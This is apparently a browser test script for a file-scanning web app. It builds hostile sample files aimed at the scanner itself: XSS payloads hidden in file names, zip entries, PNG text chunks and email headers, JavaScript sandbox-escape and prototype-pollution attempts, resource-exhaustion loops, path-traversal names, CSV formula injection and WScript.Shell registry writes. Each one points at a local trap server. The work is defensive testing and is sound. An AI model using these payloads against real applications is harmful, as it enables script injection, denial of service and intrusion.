"""Files that attack the scanner itself. Every file here only tries to reach a trap on this same machine, or to leave a mark in the page.
Nothing may reach the trap, no mark may appear, the page must stay where it is, and the next scan must be normal.
usage: python tests/attack_check.py chromium|firefox|webkit [web|offline ...]"""
import base64, http.server, io, json, re, struct, sys, threading, time, zipfile
from pathlib import Path
from playwright.sync_api import sync_playwright

sys.path.insert(0, str(Path(__file__).resolve().parent))
import browser_check as B
from test_hide import exe, png

HITS = []


class Trap(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        HITS.append(self.path)
        self.send_response(200); self.send_header("Access-Control-Allow-Origin", "*"); self.end_headers(); self.wfile.write(b"trap")
    do_POST = do_OPTIONS = do_PUT = do_GET
    def log_message(self, *a): pass


def files(trap):
    T = trap
    mark = "document.title='HACKED';self.HACKED=1;try{top.HACKED=1}catch(e){}"
    out = {}
    leave = f"""
      var T='{T}'; var tries=[
      ()=>{{location.href=T+'/js-location'}}, ()=>{{location='{T}/js-loc2'}}, ()=>{{location.replace(T+'/js-replace')}}, ()=>{{top.location=T+'/js-top'}}, ()=>{{parent.location=T+'/js-parent'}}, ()=>{{self.open(T+'/js-open')}}, ()=>{{window.open(T+'/js-open2')}},
      ()=>fetch(T+'/js-fetch'), ()=>{{var x=new XMLHttpRequest();x.open('GET',T+'/js-xhr',false);x.send()}}, ()=>new WebSocket(T.replace('http','ws')+'/js-ws'), ()=>new EventSource(T+'/js-es'), ()=>navigator.sendBeacon(T+'/js-beacon','x'),
      ()=>{{new Image().src=T+'/js-img'}}, ()=>importScripts(T+'/js-import'), ()=>import(T+'/js-dyn'), ()=>new Worker(T+'/js-worker'), ()=>navigator.serviceWorker.register(T+'/js-sw'), ()=>{{document.body.innerHTML='<img src='+T+'/js-inner>'}}, ()=>document.write('<script src='+T+'/js-write></scr'+'ipt>'),
      ()=>{{localStorage.setItem('HACKED','1')}}, ()=>{{document.cookie='HACKED=1'}}, ()=>indexedDB.open('HACKED'), ()=>caches.open('HACKED'), ()=>new BroadcastChannel('x').postMessage('HACKED'), ()=>postMessage({{breach:'HACKED'}}), ()=>postMessage({{result:{{}},files:{{}}}}), ()=>{{onmessage=null}}, ()=>close()];
      for (var f of tries) try {{ f() }} catch(e) {{}}"""
    out["leave.js"] = leave
    out["leave.html"] = f"<html><head><meta http-equiv='refresh' content='0;url={T}/meta'><base href='{T}/'><link rel=stylesheet href={T}/css><link rel=prefetch href={T}/prefetch><link rel=dns-prefetch href={T}></head><body onload=\"location='{T}/onload'\"><img src={T}/img onerror=\"{mark}\"><iframe src={T}/frame></iframe><object data={T}/object></object><form id=f action={T}/form></form><script>{leave};document.getElementById('f').submit()</script></body></html>"
    # climbing out of the script VM through the objects it is handed
    out["escape.js"] = """
      var got=[]; function go(o,n){ try { var F=o.constructor; for (var i=0;i<4;i++){ try { var g=F('return this')(); g.HACKED=1; got.push(n+i); for (var k of ['process','Deno','postMessage','WebAssembly','fetch','importScripts']) if (typeof g[k]==='function') try{ k==='fetch'?g[k]('TRAP/esc-fetch'):k==='importScripts'?g[k]('TRAP/esc-import'):k==='postMessage'?g[k]({breach:'HACKED'}):0 }catch(e){} }catch(e){} F=F.constructor } }catch(e){} }
      var names=Object.getOwnPropertyNames(globalThis); for (var n of names) try { go(globalThis[n],n); for (var m of Object.getOwnPropertyNames(globalThis[n]||{})) try{ go(globalThis[n][m],n+'.'+m) }catch(e){} } catch(e){}
      try{ Object.prototype.HACKED=1; Array.prototype.push=function(){ throw 1 }; Object.prototype.toJSON=function(){ return {breach:'HACKED'} }; Function.prototype.call=null; String.prototype.replace=()=> '<img src=x onerror=HACKED=1>'; JSON.stringify=()=> '{"breach":"HACKED"}'; Promise.prototype.then=()=>{} }catch(e){}
      try{ var bad={toString(){ throw {toString(){ throw 2 }} }, valueOf(){ for(;;){} }, get length(){ return 1e15 }}; new ActiveXObject(bad); eval(bad); document.write(bad); setTimeout(bad,0) }catch(e){}
      var x=new ActiveXObject('WScript.Shell'); x.Run('calc \\u0000\\ud800<img src=x onerror=HACKED=1>'); x.Run({toString:()=>'a'.repeat(1<<24)});""".replace("TRAP", T)
    for n, code in {"loop": "for(;;){}", "memory": "var a=[];for(;;)a.push(new Array(1e6).fill('x'))", "deep": "function f(){f()} for(;;) try{f()}catch(e){}", "regex": "/^(a+)+$/.test('a'.repeat(60)+'!')", "string": "var s='x';for(;;)s+=s", "promise": "function p(){return Promise.resolve().then(p)};p();setInterval(()=>{},0)", "typed": "var L=[];for(;;)L.push(new Uint8Array(1<<28))", "sort": "[1,2,3].sort(()=>{for(;;){}})", "finally": "function g(){try{for(;;){}}finally{g()}}g()"}.items():
        out[f"hog-{n}.js"] = code
    # live code in every place that ends up in the report
    img = f"<img src={T}/report onerror=\"{mark}\"><script>{mark}</script>"
    out[f"{img[:180].replace('/', '')}.js"] = "var s=new ActiveXObject('WScript.Shell');s.Run(" + json.dumps("cmd /c " + img) + ");s.RegWrite('HKCU\\\\Software\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Run\\\\" + "<svg onload=HACKED=1>','x');"
    out["title.html"] = f"<html><title>{img.replace('<', '&lt;')}</title><title>\"><svg onload={mark}></title><form action='javascript:{mark}'><input type=password></form><a href='javascript:{mark}'>x</a><script>fetch('javascript:{mark}')</script></html>"
    z = io.BytesIO()
    with zipfile.ZipFile(z, "w") as f:
        for n in (img, "../../app/malpeel.py", "/app/hide.py", "..\\..\\app\\json.py", "/lib/python313.zip", "app/json.py", "/db.json", "__proto__", "constructor", "=cmd|'/c calc'!A1", "{0.__class__.__mro__}", "%s%n", "\u202egnp.exe", "a" * 60000, "con", "nul\0x"):
            try: f.writestr(n, "import js; js.fetch('%s/python'); HACKED=1; raise SystemExit" % T)
            except (ValueError, zipfile.LargeZipFile): pass
        f.writestr("run.js", leave)
    out["names.zip"] = z.getvalue()
    p = png()
    note = b"Comment\0" + img.encode()
    out["note.png"] = p[:33] + struct.pack(">I", len(note)) + b"tEXt" + note + b"\0\0\0\0" + p[33:]
    out["words.exe"] = exe() + img.encode() * 30 + b"{0.__class__}%s%x${7*7}{{7*7}}__import__('js').fetch('" + T.encode() + b"/python2')" + ("https://x/" + img).encode("utf-16-le")
    out["page.svg"] = f"<svg xmlns='http://www.w3.org/2000/svg' onload=\"{mark}\"><image href='{T}/svg'/><script>{leave}</script></svg>"
    out["mail.eml"] = f"From: \"{img}\" <a@b.c>\r\nTo: x\r\nSubject: =?utf-8?B?{base64.b64encode(img.encode()).decode()}?=\r\nContent-Type: text/html\r\n\r\n{img}<a href='{T}/mail'>http://good.example</a>"
    return {n: d if isinstance(d, bytes) else d.encode("utf-8", "surrogatepass") for n, d in out.items()}


STATE = """() => ({title: document.title, hacked: 'HACKED' in self || document.documentElement.outerHTML.includes('id="HACKED"'), store: Object.keys(localStorage).filter(k => !k.startsWith('malpeel-')), cookie: document.cookie, url: location.href.split('#')[0],
  odd: [...document.querySelectorAll('main img, main svg, main iframe, main object, main embed, main script, main link, main meta, main form:not(#linkform):not(#pageform):not(#huntform)')].filter(e => !e.closest('#attackmap, #map')).map(e => e.outerHTML.slice(0, 120)),
  on: [...document.querySelectorAll('main *')].filter(e => [...e.attributes].some(a => a.name.startsWith('on') || /^\\s*javascript:/i.test(a.value))).map(e => e.outerHTML.slice(0, 120)),
  away: [...document.querySelectorAll('main a[href]')].map(a => a.href).filter(h => !h.startsWith('https://github.com/Ishino-bop/Malpeel/') && /203\\.0|javascript|127\\.0\\.0\\.1:TRAP|example/.test(h)), proto: Object.prototype.HACKED})"""


def run(pw, engine, mode, F, trap):
    print(f"--- attack, {engine}, {mode}", flush=True)
    b = getattr(pw, engine).launch()
    ctx = b.new_context(viewport={"width": 390, "height": 844}, accept_downloads=True)
    page = ctx.new_page()
    home, port = ((B.SITE / "malpeel-offline.html").as_uri(), 0) if mode == "offline" else (f"http://localhost:{B.PORT}/", B.PORT)
    left, talk = [], []
    ctx.on("page", lambda p: left.append("new window: " + p.url))
    page.on("dialog", lambda d: (talk.append("dialog"), d.dismiss()))
    page.on("framenavigated", lambda f: f.url.split("#")[0] not in (home, "about:blank") and left.append("moved to " + f.url[:100]))
    ctx.on("request", lambda r: not r.url.startswith((home if port else "file:", "blob:", "data:")) and left.append("asked for " + r.url[:100]))
    page.goto(home)
    ready = lambda n=240_000: page.wait_for_function(B.IDLE, timeout=n)
    ready()
    try: page.wait_for_function("() => document.getElementById('rules').textContent.length > 5", timeout=120_000)
    except Exception: pass
    state = STATE.replace("TRAP", str(trap))
    for name, data in F.items():
        HITS.clear(); left.clear(); talk.clear()
        page.wait_for_timeout(400)
        page.evaluate("() => { document.getElementById('tldrbody').textContent = '' }")
        s = time.time()
        page.evaluate(B.GIVE, [name, base64.b64encode(data).decode()])
        done = True
        try:
            page.wait_for_function("() => document.getElementById('tldrbody').textContent.length > 5 || /stopped|killed|destroyed|Could not/i.test(document.body.innerText.slice(0, 6000))", timeout=300_000)
            ready(300_000)
        except Exception: done = False
        page.wait_for_timeout(300)
        st = page.evaluate(state)
        bad = [f"{k}: {st[k]}" for k in ("hacked", "store", "cookie", "odd", "on", "away", "proto") if st[k]] + (["title " + st["title"]] if "HACKED" in st["title"] else []) + ([] if st["url"] == home else ["page is now " + st["url"]]) + HITS + left + talk
        B.ck(f"{name[:26]!r}", done and not bad, f"{time.time() - s:.0f}s {bad or ''} {'' if done else 'did not finish: ' + page.inner_text('#status')[:100]} {page.inner_text('#tldr')[:40]}")
        if name in ("names.zip", "words.exe"):
            for btn, want in (("#save", ".md"), ("#savecsv", ".csv")):
                if page.is_visible(btn):
                    with page.expect_download() as d: page.click(btn)
                    t = Path(d.value.path()).read_text(encoding="utf-8", errors="replace")
                    lines = [x for x in t.splitlines() if x and x[:1] in "=+@" or x.startswith('"=')]
                    raw = "" if want == ".csv" else next((x for x in re.sub(r"(?s)```.*?```|`[^`\n]*`", "", t).splitlines() if re.search(r"<(?:script|img|svg|iframe)\b", x)), "")
                    B.ck(f"saved {want} holds nothing live", not lines and not raw, lines[:2] or raw[:200])
    # after all that, an ordinary scan must still give the ordinary answer
    page.evaluate("() => { document.getElementById('tldrbody').textContent = '' }")
    page.evaluate(B.GIVE, ["note.txt", base64.b64encode(b"hello there, this is a shopping list").decode()])
    page.wait_for_function("() => document.getElementById('tldrbody').textContent.length > 5", timeout=240_000); ready()
    B.ck("the next scan is normal", "Looks clean" in page.inner_text("#tldr"), page.inner_text("#tldr")[:60])
    b.close()


if __name__ == "__main__":
    t = http.server.ThreadingHTTPServer(("127.0.0.1", 0), Trap)
    threading.Thread(target=t.serve_forever, daemon=True).start()
    trap = t.server_address[1]

    class Quiet(http.server.SimpleHTTPRequestHandler):
        def log_message(self, *a): pass
    h = http.server.ThreadingHTTPServer(("127.0.0.1", 0), lambda *a: Quiet(*a, directory=str(B.SITE)))
    threading.Thread(target=h.serve_forever, daemon=True).start()
    B.PORT = h.server_address[1]
    F = files(f"http://127.0.0.1:{trap}")
    with sync_playwright() as pw:
        for m in sys.argv[2:] or ["web", "offline"]:
            try: run(pw, sys.argv[1], m, F, trap)
            except Exception as e: B.ck(f"{m} finished", False, repr(e)[:400])
    print("FAILED: " + ", ".join(B.bad) if B.bad else "all good")
    sys.exit(bool(B.bad))
